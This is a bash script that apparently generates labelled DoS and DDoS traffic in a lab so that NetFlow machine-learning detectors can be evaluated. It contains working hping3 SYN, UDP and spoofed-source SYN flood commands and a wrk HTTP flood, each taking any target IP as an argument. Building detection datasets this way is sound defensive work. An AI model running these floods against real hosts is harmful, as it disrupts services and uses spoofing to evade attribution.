#!/usr/bin/env bash

# Isolated DoS / DDoS traffic simulation script for NetFlow ML evaluation.
# Runs paced L3/L4 floods (hping3) and L7 HTTP floods (wrk) against a lab target
# and logs exact start/end timestamps for ground-truth flow labeling.

set -u

# Default parameters (override via command-line arguments)
MODE="${1:-all}"            # syn | udp | ddos | http | all
TARGET_IP="${2:-10.10.2.10}"
TARGET_PORT="${3:-80}"
DURATION="${4:-30}"         # Duration per attack phase in seconds
INTERVAL_US="${5:-1000}"    # Microseconds between packets (1000 = 1000 pps, 200 = 5000 pps)
HTTP_CONNS="${6:-100}"      # Concurrent connections for wrk HTTP flood
COOLDOWN="${7:-10}"         # Pause between phases in 'all' mode (seconds)

LOG_FILE="testbed/datasets/attack_log.csv"

# Ensure output directory and CSV header exist
init_log() {
    mkdir -p "$(dirname "$LOG_FILE")"
    if [ ! -f "$LOG_FILE" ]; then
        echo "start_epoch,end_epoch,attack_type,tool,target_ip,target_port,params" > "$LOG_FILE"
    fi
}

# Append a completed attack phase to the ground-truth log
log_event() {
    local start_ts="$1"
    local end_ts="$2"
    local attack_type="$3"
    local tool="$4"
    local port="$5"
    local params="$6"
    echo "${start_ts},${end_ts},${attack_type},${tool},${TARGET_IP},${port},${params}" >> "$LOG_FILE"
}

# Verify required binary is installed
require_cmd() {
    if ! command -v "$1" >/dev/null 2>&1; then
        echo "[!] Missing required tool: $1"
        exit 1
    fi
}

# Verify root/CAP_NET_RAW for raw socket tools
require_root() {
    if [ "$(id -u)" -ne 0 ]; then
        echo "[!] hping3 requires root privileges (run with sudo or inside attacker container with NET_RAW)."
        exit 1
    fi
}

# Run a time-boxed command and ignore timeout exit code 124
run_timed() {
    timeout "${DURATION}s" "$@"
    local rc=$?
    if [ "$rc" -ne 0 ] && [ "$rc" -ne 124 ]; then
        echo "[!] Command exited with status $rc"
    fi
}

# 1. TCP SYN Flood (single source -> high SYN ratio, tiny packets)
run_syn_flood() {
    require_cmd hping3
    require_root
    echo "[*] Starting TCP SYN flood -> ${TARGET_IP}:${TARGET_PORT} (interval=${INTERVAL_US}us, duration=${DURATION}s)"
    local start_ts
    start_ts=$(date +%s)

    run_timed hping3 -S -p "$TARGET_PORT" -i "u${INTERVAL_US}" --quiet "$TARGET_IP"

    local end_ts
    end_ts=$(date +%s)
    log_event "$start_ts" "$end_ts" "dos_syn_flood" "hping3" "$TARGET_PORT" "interval_us=${INTERVAL_US}"
    echo "[+] Finished TCP SYN flood (${start_ts} -> ${end_ts})"
}

# 2. UDP Volumetric Flood (single source -> high bytes/sec and packets/sec)
run_udp_flood() {
    require_cmd hping3
    require_root
    local udp_port=53
    echo "[*] Starting UDP volumetric flood -> ${TARGET_IP}:${udp_port} (payload=1024B, interval=${INTERVAL_US}us, duration=${DURATION}s)"
    local start_ts
    start_ts=$(date +%s)

    run_timed hping3 --udp -p "$udp_port" -d 1024 -i "u${INTERVAL_US}" --quiet "$TARGET_IP"

    local end_ts
    end_ts=$(date +%s)
    log_event "$start_ts" "$end_ts" "dos_udp_flood" "hping3" "$udp_port" "payload=1024B;interval_us=${INTERVAL_US}"
    echo "[+] Finished UDP volumetric flood (${start_ts} -> ${end_ts})"
}

# 3. Spoofed Multi-Source DDoS SYN Flood (random source IPs -> massive unique_src_ip spike)
run_ddos_spoofed() {
    require_cmd hping3
    require_root
    echo "[*] Starting spoofed DDoS SYN flood -> ${TARGET_IP}:${TARGET_PORT} (interval=${INTERVAL_US}us, duration=${DURATION}s)"
    local start_ts
    start_ts=$(date +%s)

    run_timed hping3 -S --rand-source -p "$TARGET_PORT" -i "u${INTERVAL_US}" --quiet "$TARGET_IP"

    local end_ts
    end_ts=$(date +%s)
    log_event "$start_ts" "$end_ts" "ddos_syn_spoofed" "hping3" "$TARGET_PORT" "rand_source=true;interval_us=${INTERVAL_US}"
    echo "[+] Finished spoofed DDoS SYN flood (${start_ts} -> ${end_ts})"
}

# 4. L7 HTTP Flood (valid TCP handshakes -> tests behavioral ML separation from normal web traffic)
run_http_flood() {
    require_cmd wrk
    echo "[*] Starting HTTP L7 flood -> http://${TARGET_IP}:${TARGET_PORT}/ (conns=${HTTP_CONNS}, duration=${DURATION}s)"
    local start_ts
    start_ts=$(date +%s)

    wrk -t4 -c"$HTTP_CONNS" -d"${DURATION}s" "http://${TARGET_IP}:${TARGET_PORT}/" >/dev/null

    local end_ts
    end_ts=$(date +%s)
    log_event "$start_ts" "$end_ts" "dos_http_flood" "wrk" "$TARGET_PORT" "threads=4;conns=${HTTP_CONNS}"
    echo "[+] Finished HTTP L7 flood (${start_ts} -> ${end_ts})"
}

# Main execution
init_log

case "$MODE" in
    syn)
        run_syn_flood
        ;;
    udp)
        run_udp_flood
        ;;
    ddos)
        run_ddos_spoofed
        ;;
    http)
        run_http_flood
        ;;
    all)
        run_syn_flood
        echo "[*] Cooldown ${COOLDOWN}s..."
        sleep "$COOLDOWN"

        run_udp_flood
        echo "[*] Cooldown ${COOLDOWN}s..."
        sleep "$COOLDOWN"

        run_ddos_spoofed
        echo "[*] Cooldown ${COOLDOWN}s..."
        sleep "$COOLDOWN"

        run_http_flood
        ;;
    *)
        echo "Usage: $0 <syn|udp|ddos|http|all> [target_ip] [target_port] [duration_sec] [interval_us] [http_conns] [cooldown_sec]"
        exit 1
        ;;
esac

echo "[*] Attack timestamps saved to: ${LOG_FILE}"
